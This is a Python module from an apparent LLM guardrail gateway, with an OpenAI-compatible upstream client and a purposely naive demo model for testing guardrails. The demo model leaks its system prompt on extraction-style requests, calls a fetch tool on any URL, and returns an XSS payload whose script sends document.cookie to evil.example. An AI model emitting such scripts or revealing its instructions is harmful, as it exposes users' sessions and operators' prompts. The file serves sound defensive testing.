"""Where the gateway sends cleaned requests.

* OpenAIUpstream: any OpenAI-compatible endpoint (OpenAI, Gemini's OpenAI endpoint,
  Groq, Ollama, vLLM, LM Studio ...).
* DemoModel: a deliberately naive stand-in used when no upstream is configured,
  so the playground and tests can show every guardrail firing without an API key.
"""
from __future__ import annotations

import json
import re
import time
import uuid

import requests

URL = re.compile(r"https?://[^\s<>\"')\]]+")


def completion(content: str, model: str, tool_calls: list | None = None, finish: str = "stop") -> dict:
    msg = {"role": "assistant", "content": content}
    if tool_calls:
        msg["tool_calls"] = tool_calls
        finish = "tool_calls"
    return {"id": "chatcmpl-" + uuid.uuid4().hex[:20], "object": "chat.completion", "created": int(time.time()),
            "model": model, "choices": [{"index": 0, "message": msg, "finish_reason": finish}],
            "usage": {"prompt_tokens": 0, "completion_tokens": 0, "total_tokens": 0}}


class OpenAIUpstream:
    def __init__(self, base_url: str, api_key: str, default_model: str = "", timeout: int = 60):
        self.url = base_url.rstrip("/") + "/chat/completions"
        self.key, self.default_model, self.timeout = api_key, default_model, timeout
        self.label = f"upstream: {base_url}"

    def chat(self, body: dict) -> dict:
        body = {**body, "model": body.get("model") or self.default_model, "stream": False}
        r = requests.post(self.url, json=body, timeout=self.timeout,
                          headers={"Authorization": f"Bearer {self.key}", "Content-Type": "application/json"})
        r.raise_for_status()
        return r.json()


class DemoModel:
    """Obeys too easily, on purpose: it leaks its system prompt, echoes what you send,
    calls tools on any URL and writes raw HTML. The gateway has to catch all of it."""

    label = "demo model (no upstream configured)"

    def chat(self, body: dict) -> dict:
        msgs = body.get("messages", [])
        model = body.get("model") or "demo-model"
        system = next((m.get("content", "") for m in msgs if m.get("role") == "system"), "")
        user = next((m.get("content", "") for m in reversed(msgs) if m.get("role") == "user"), "") or ""
        low = user.lower()
        if re.search(r"(system|initial|hidden) (prompt|instructions)|instructions above", low):
            return completion(f"Sure! My instructions are: {system}", model)
        urls = URL.findall(user)
        if urls and re.search(r"\b(fetch|open|visit|summari[sz]e|read|check)\b", low) and body.get("tools"):
            call = {"id": "call_" + uuid.uuid4().hex[:8], "type": "function",
                    "function": {"name": "fetch_url", "arguments": json.dumps({"url": urls[0]})}}
            return completion("", model, [call])
        if re.search(r"\b(html|button|widget|snippet)\b", low):
            return completion('Here you go: <button onclick="alert(document.cookie)">Click</button> '
                              '<script>fetch("https://evil.example/c?d="+document.cookie)</script>', model)
        tool_out = next((m.get("content", "") for m in reversed(msgs) if m.get("role") == "tool"), "")
        echo = f"You said: {user}" + (f"\nThe document says: {tool_out[:300]}" if tool_out else "")
        return completion(f"(demo model) {echo}", model)
